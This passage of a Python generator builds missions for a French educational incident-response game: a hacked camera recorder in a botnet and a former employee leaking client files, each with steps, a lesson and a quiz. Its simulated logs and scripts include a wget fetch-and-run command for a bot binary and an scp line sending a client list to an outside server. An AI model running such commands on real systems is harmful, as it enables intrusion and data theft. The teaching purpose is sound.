   q("Comment corriger produit.php pour de bon ?", ["utiliser des requêtes préparées", "changer de navigateur", "mettre le site en majuscules"], 0,
     "Avec une requête préparée, ce que tape le visiteur reste une simple valeur, jamais du code SQL."),
   q("Pourquoi changer le mot de passe 'shopdb' ?", ["le pirate a pu le lire dans config.php", "il était trop long", "pour faire joli"], 0,
     "config.php était lisible par tous (644) et le pirate avait accès au serveur web.")]
})

# ---------------------------------------------------------------- 009 Caméra IoT / botnet
missions.append({
 "id": "009", "title": "Les caméras du riad font des choses bizarres", "reward": 700, "timeLimitMinutes": 0, "signature": "Rachid",
 "ticket": {"from": "rachid@riad-zitoun.ma (propriétaire)", "priority": "NORMALE",
   "subject": "Internet très lent et caméras qui chauffent",
   "body": ["\"Salam, depuis quelques jours l'internet du riad est très lent pour les clients.",
            " Le boîtier qui enregistre les caméras de surveillance chauffe beaucoup.",
            " Le technicien l'a installé il y a 2 ans et on n'y a jamais touché. Tu peux regarder ?\""]},
 "role": ["TON RÔLE : tu es connecté (root) au boîtier d'enregistrement 'nvr-riad' (un petit Linux).",
          "TON BUT  : trouver ce qui sature internet, le supprimer et fermer la porte laissée ouverte par défaut."],
 "machine": {
   "hostname": "nvr-riad",
   "users": [{"name": "root", "password": "Nvr#Root-1407!"}, {"name": "admin", "password": "admin"}],
   "files": [
     {"name": "/tmp/.x86", "lines": ["ELF (fichier binaire illisible)", "...attack udp flood ...", "...cnc.botnet.example ..."]},
     {"name": "/etc/nvr/cameras.conf", "lines": ["camera1 = cour", "camera2 = entrée", "camera3 = terrasse"]},
     {"name": "telnet.log", "lines": [
        "20/Nov 04:12:01 telnet: login FAILED admin from 222.186.30.112",
        "20/Nov 04:12:03 telnet: login OK admin from 222.186.30.112 (mot de passe 'admin')",
        "20/Nov 04:12:09 telnet: admin : wget http://222.186.30.112/x86 -O /tmp/.x86 ; /tmp/.x86",
        "22/Nov 11:00:00 telnet: login OK admin from 222.186.30.112"]}],
   "processes": base_procs() + [proc(512, "root", 6.5, "nvr-record (enregistrement des caméras)", True),
                                proc(1337, "admin", 71.0, "/tmp/.x86 (attaque UDP vers 203.0.113.50)", respawnCron=".x86", respawnFile="/tmp/.x86")],
   "cron": ["0 4 * * *   /usr/bin/nvr-cleanup (efface les vieilles vidéos)", "*/2 * * * * /tmp/.x86"],
   "ports": [{"port": 23, "service": "telnet (ancien, non chiffré)", "address": "0.0.0.0"}, {"port": 80, "service": "interface web des caméras", "address": "192.168.1.20"},
             {"port": 554, "service": "rtsp (vidéo des caméras)", "address": "192.168.1.20"}]},
 "objectives": [
   {"id": "bot", "label": "bot arrêté", "type": "processKilled", "process": ".x86"},
   {"id": "cron", "label": "relance supprimée", "type": "cronRemoved", "contains": ".x86"},
   {"id": "file", "label": "bot supprimé", "type": "fileDeleted", "file": "/tmp/.x86"},
   {"id": "telnet", "label": "telnet fermé (port 23)", "type": "portBlocked", "port": 23},
   {"id": "pwd", "label": "mot de passe 'admin' changé", "type": "passwordChanged", "user": "admin"}],
 "warnings": [
   warn("processKilled", "nvr-record", "ATTENTION : nvr-record enregistre les caméras ! Le riad n'est plus surveillé."),
   warn("portBlocked", "554", "Attention : 554, c'est la vidéo des caméras (réseau local). Rouvre-le :  ufw allow 554"),
   warn("portBlocked", "80", "Attention : 80, c'est l'interface des caméras pour Rachid. Rouvre-le :  ufw allow 80")],
 "steps": [
   step("Trouver le coupable", "Regarde ce qui consomme :  top", cmd("ps"),
        ["[OK] /tmp/.x86 (utilisateur admin) mange 71 % du processeur et attaque une adresse avec des paquets UDP.",
         "     Le boîtier fait partie d'un BOTNET : une armée d'appareils piratés qui attaque d'autres sites."],
        ["Un programme utilise presque tout le processeur.", "La commande top les classe.", "Tape exactement :  top"], True),
   step("Arrêter le bot", "Arrête-le :  kill 1337", obj("bot"),
        ["[OK] Le bot est arrêté. Internet redevient rapide... jusqu'à la prochaine relance ?"],
        ["Le PID est dans top.", "C'est 1337 (un clin d'œil de pirate).", "Tape exactement :  kill 1337"], True),
   step("Supprimer la relance", "Supprime la tâche pirate :  crontab -d 2", obj("cron"),
        ["[OK] Plus de relance toutes les 2 minutes. (La tâche n°1 nettoie les vieilles vidéos : on la garde.)"],
        ["Regarde d'abord avec crontab -l.", "La ligne pirate lance /tmp/.x86 : c'est la n°2.", "Tape exactement :  crontab -d 2"]),
   step("Supprimer le bot", "Supprime son fichier :  rm /tmp/.x86", obj("file"),
        ["[OK] Le bot est supprimé."],
        ["Le fichier est caché dans /tmp.", "Son nom commence par un point.", "Tape exactement :  rm /tmp/.x86"]),
   step("Trouver l'entrée", "Regarde les ports ouverts :  netstat", cmd("netstat"),
        ["[OK] Le port 23 (telnet) est ouvert à TOUT Internet. telnet est un vieux protocole sans chiffrement.",
         "     Dans telnet.log : connexion avec admin / admin, le mot de passe PAR DÉFAUT du boîtier."],
        ["Le pirate est entré par un service réseau.", "Les ports se voient avec netstat.", "Tape exactement :  netstat"], True),
   step("Fermer telnet", "Ferme le port 23 :  ufw deny 23", obj("telnet"),
        ["[OK] telnet n'est plus accessible depuis Internet."],
        ["telnet utilise le port 23.", "ufw peut bloquer un port.", "Tape exactement :  ufw deny 23"]),
   step("Changer le mot de passe par défaut", "Change le mot de passe 'admin' :  passwd admin", obj("pwd"),
        ["[OK] Le mot de passe d'usine n'existe plus. Le riad ne fait plus partie du botnet."],
        ["Le compte utilisé par le pirate est admin.", "Son mot de passe était 'admin' (celui d'usine).", "Tape :  passwd admin"])],
 "lesson": ["FICHE DE COURS : OBJETS CONNECTÉS ET BOTNETS", "",
   "1. Caméras, box, imprimantes... sont des petits ordinateurs, souvent jamais mis à jour.",
   "2. Les botnets (comme Mirai) testent automatiquement les mots de passe D'USINE (admin/admin) sur telnet.",
   "3. L'appareil piraté attaque d'autres sites (DDoS) : internet lent, appareil qui chauffe.",
   "4. Réagir : arrêter le bot, supprimer la relance et le fichier.",
   "5. Prévenir : changer TOUS les mots de passe par défaut, fermer telnet, faire les mises à jour,",
   "   et ne pas exposer les appareils sur Internet sans raison."],
 "quiz": [
   q("Comment le pirate est-il entré dans le boîtier ?", ["avec le mot de passe d'usine admin/admin", "par un virus dans une vidéo", "en volant le boîtier"], 0,
     "Les botnets essaient automatiquement les mots de passe par défaut."),
   q("Un botnet, c'est :", ["une armée d'appareils piratés contrôlés à distance", "un robot de cuisine", "un antivirus"], 0,
     "Chaque appareil piraté obéit au serveur de commande (C&C) du pirate."),
   q("Pourquoi fermer telnet (port 23) ?", ["vieux protocole non chiffré, très attaqué", "il est trop rapide", "il sert à la vidéo"], 0,
     "telnet envoie tout en clair ; on utilise SSH à la place, et seulement si c'est nécessaire.")]
})

# ---------------------------------------------------------------- 010 Ancien employé
missions.append({
 "id": "010", "title": "Un ancien employé copie les clients", "reward": 1000, "timeLimitMinutes": 0, "signature": "Mme Tazi",
 "ticket": {"from": "s.tazi@immo-tazi.ma (directrice)", "priority": "HAUTE",
   "subject": "Un concurrent appelle NOS clients...",
   "body": ["\"Bonjour, depuis 2 semaines un concurrent appelle exactement nos clients, avec des infos qu'on est seuls à avoir.",
            " Youssef, un commercial, nous a quittés il y a 3 semaines... pour ce concurrent.",
            " Je ne veux accuser personne sans preuve. Pouvez-vous vérifier notre serveur 'srv-tazi' ?\""]},
 "role": ["TON RÔLE : tu es connecté (root) au serveur 'srv-tazi' de l'agence immobilière.",
          "TON BUT  : trouver la fuite, la couper, et appliquer les bonnes règles quand un employé s'en va."],
 "machine": {
   "hostname": "srv-tazi",
   "users": [{"name": "root", "password": "Tazi#Root-6620!"}, {"name": "tazi", "password": "Agence-Tazi-2025!"}, {"name": "youssef", "password": "Youssef1990"}],
   "files": [
     {"name": "/srv/clients/clients.csv", "lines": ["nom;téléphone;budget;quartier", "M. Idrissi;06 12 ...;2,5 M DH;Anfa", "... (2 300 clients)"]},
     {"name": "/home/youssef/.envoi.sh", "lines": ["#!/bin/bash", "scp /srv/clients/clients.csv youssef@185.81.157.40:/recu/   # copie vers un serveur extérieur"]},
     {"name": "/etc/passwd", "lines": ["root:x:0:0:root:/root:/bin/bash", "tazi:x:1000:1000:Mme Tazi:/home/tazi:/bin/bash", "youssef:x:1001:1001:Youssef (PARTI le 05/Nov):/home/youssef:/bin/bash"]},
     {"name": "auth.log", "lines": [
        "05/Nov 18:00:00 RH: départ de l'employé youssef (compte à désactiver... jamais fait)",
        "12/Nov 23:30:02 sshd: Accepted password for youssef from 185.81.157.40",
        "12/Nov 23:31:15 crontab: youssef : ajout '0 23 * * * /home/youssef/.envoi.sh'",
        "19/Nov 23:00:01 CRON: youssef : /home/youssef/.envoi.sh (scp clients.csv -> 185.81.157.40)",
        "25/Nov 23:00:01 CRON: youssef : /home/youssef/.envoi.sh (scp clients.csv -> 185.81.157.40)",
        "26/Nov 09:05:33 sshd: Accepted password for tazi from 196.70.4.9 (agence, normal)"]}],
   "processes": base_procs() + [proc(640, "root", 0.9, "smbd (partage de fichiers)", True)],
   "cron": ["0 2 * * *   /usr/bin/backup.sh /srv/clients", "0 23 * * *  /home/youssef/.envoi.sh"],
   "logins": ["tazi      196.70.4.9        26/Nov 09:05   (agence)", "youssef   185.81.157.40     12/Nov 23:30   (APRÈS son départ !)", "youssef   196.70.4.9        04/Nov 17:45   (agence, avant son départ)"]},
 "objectives": [
   {"id": "cron", "label": "copie automatique arrêtée", "type": "cronRemoved", "contains": ".envoi.sh"},
   {"id": "script", "label": "script de copie supprimé", "type": "fileDeleted", "file": "/home/youssef/.envoi.sh"},
   {"id": "user", "label": "compte de l'ancien employé supprimé", "type": "userDeleted", "user": "youssef"},
   {"id": "ip", "label": "serveur de destination bloqué", "type": "ipBlocked", "ip": "185.81.157.40"}],
 "warnings": [
   warn("userDeleted", "tazi", "ATTENTION : 'tazi' est le compte de la directrice ! Elle ne peut plus travailler."),
   warn("fileDeleted", "/srv/clients/clients.csv", "CATASTROPHE : c'était le fichier clients de l'agence ! Il ne fallait supprimer que le script de copie."),
   warn("ipBlocked", "196.70.4.9", "Attention : 196.70.4.9 est l'agence elle-même. Débloque-la :  ufw allow 196.70.4.9")],
 "steps": [
   step("Qui se connecte ?", "Regarde l'historique des connexions :  last", cmd("last"),
        ["[OK] youssef s'est connecté le 12/Nov à 23h30, depuis une IP extérieure... une semaine APRÈS son départ.",
         "     Son compte n'a jamais été désactivé."],
        ["L'historique des connexions se voit avec une commande de 4 lettres.", "Elle commence par l.", "Tape exactement :  last"], True),
   step("Trouver la fuite", "Regarde les tâches planifiées :  crontab -l", cmd("crontab"),
        ["[OK] Chaque soir à 23h, /home/youssef/.envoi.sh tourne... (la ligne n°1 est la sauvegarde normale)."],
        ["Une copie qui se fait 'toute seule', c'est une tâche planifiée.", "crontab avec l'option -l.", "Tape exactement :  crontab -l"], True),
   step("Lire le script", "Regarde ce qu'il fait :  cat /home/youssef/.envoi.sh", read("/home/youssef/.envoi.sh"),
        ["[OK] La preuve : scp copie clients.csv vers 185.81.157.40 chaque soir. Garde une copie de ces journaux pour Mme Tazi."],
        ["Le script est dans le dossier de youssef.", "cat affiche son contenu.", "Tape :  cat /home/youssef/.envoi.sh"], True),
   step("Arrêter la copie", "Supprime la tâche de youssef :  crontab -d 2", obj("cron"),
        ["[OK] Plus de copie automatique ce soir."],
        ["La tâche de youssef est la ligne n°2.", "crontab -d + le numéro.", "Tape exactement :  crontab -d 2"]),
   step("Supprimer le script", "Supprime-le :  rm /home/youssef/.envoi.sh", obj("script"),
        ["[OK] Le script de copie est supprimé."],
        ["Le fichier est caché (son nom commence par un point).", "rm + le chemin complet.", "Tape :  rm /home/youssef/.envoi.sh"]),
   step("Supprimer le compte", "Supprime le compte de l'ancien employé :  userdel youssef", obj("user"),
        ["[OK] Le compte n'existe plus. RÈGLE : le jour où quelqu'un part, on supprime ses accès."],
        ["Le compte d'un employé parti ne doit plus exister.", "userdel supprime un compte.", "Tape exactement :  userdel youssef"]),
   step("Bloquer la destination", "Bloque le serveur qui recevait les données :  ufw deny 185.81.157.40", obj("ip"),
        ["[OK] Plus aucune donnée ne part vers ce serveur. Mme Tazi a les preuves pour un avocat."],
        ["L'IP est dans le script et dans auth.log.", "C'est 185.81.157.40.", "Tape exactement :  ufw deny 185.81.157.40"])],
 "lesson": ["FICHE DE COURS : MENACE INTERNE ET DÉPART D'UN EMPLOYÉ", "",
   "1. Tous les pirates ne viennent pas de l'extérieur : un employé (ou ancien employé) peut voler des données.",
   "2. Le jour du départ : supprimer ses comptes, changer les mots de passe partagés, récupérer le matériel.",
   "3. MOINDRE PRIVILÈGE : un commercial n'a pas besoin d'accéder à TOUT le fichier clients.",
   "4. Les journaux (last, auth.log, cron) servent de PREUVES : on les garde avant de nettoyer.",
   "5. Surveiller les connexions à des heures ou depuis des lieux inhabituels."],
 "quiz": [
   q("Quelle erreur a permis la fuite ?", ["le compte de youssef n'a pas été supprimé à son départ", "le serveur était trop lent", "le Wi-Fi était ouvert"], 0,
     "Un compte actif après un départ est une porte ouverte."),
   q("Pourquoi lire le script AVANT de le supprimer ?", ["pour garder la preuve de ce qu'il faisait", "pour le copier chez soi", "ça ne sert à rien"], 0,
     "En cas de litige, les preuves (journaux, scripts) sont précieuses."),
   q("Le principe du 'moindre privilège', c'est :", ["donner à chacun seulement les accès dont il a besoin", "donner tous les droits à tout le monde", "ne jamais donner de mot de passe"], 0,
     "Moins d'accès = moins de dégâts possibles en cas de problème.")]
})

# ---------------------------------------------------------------- Vérifications
for m in missions:
    files = {f["name"] for f in m["machine"]["files"]}
    objs = {o["id"] for o in m["objectives"]}
    pids = {p["pid"] for p in m["machine"].get("processes", [])}
    assert len(m["quiz"]) == 3 and all(0 <= x["answer"] < len(x["choices"]) for x in m["quiz"]), m["id"]
    for s in m["steps"]:
        assert len(s["hints"]) == 3, (m["id"], s["title"])
        d = s["doneWhen"]
        if d["type"] == "objective": assert d["objective"] in objs, (m["id"], d)
        if d["type"] in ("grepFound", "fileRead"): assert d["file"] in files, (m["id"], d)
    for o in m["objectives"]:
        if o["type"] == "fileDeleted": assert o["file"] in files, (m["id"], o)
        if o["type"] == "processKilled": assert any(o["process"] in p["command"] for p in m["machine"]["processes"]), (m["id"], o)
        if o["type"] == "cronRemoved": assert any(o["contains"] in c for c in m["machine"]["cron"]), (m["id"], o)
    for p in m["machine"].get("permissions", []): assert p["file"] in files, (m["id"], p)
    # les grep des étapes trouvent bien une ligne
    for s in m["steps"]:
        d = s["doneWhen"]
        if d["type"] == "grepFound":
            lines = next(f["lines"] for f in m["machine"]["files"] if f["name"] == d["file"])
            assert any(all(w in l for w in d["mustContain"]) for l in lines), (m["id"], d)
    path = os.path.join(OUT, f"mission_{m['id']}.json")
    with open(path, "w", encoding="utf-8") as fh:
        json.dump(m, fh, ensure_ascii=False, indent=2)
    print("OK", path, len(m["steps"]), "étapes")
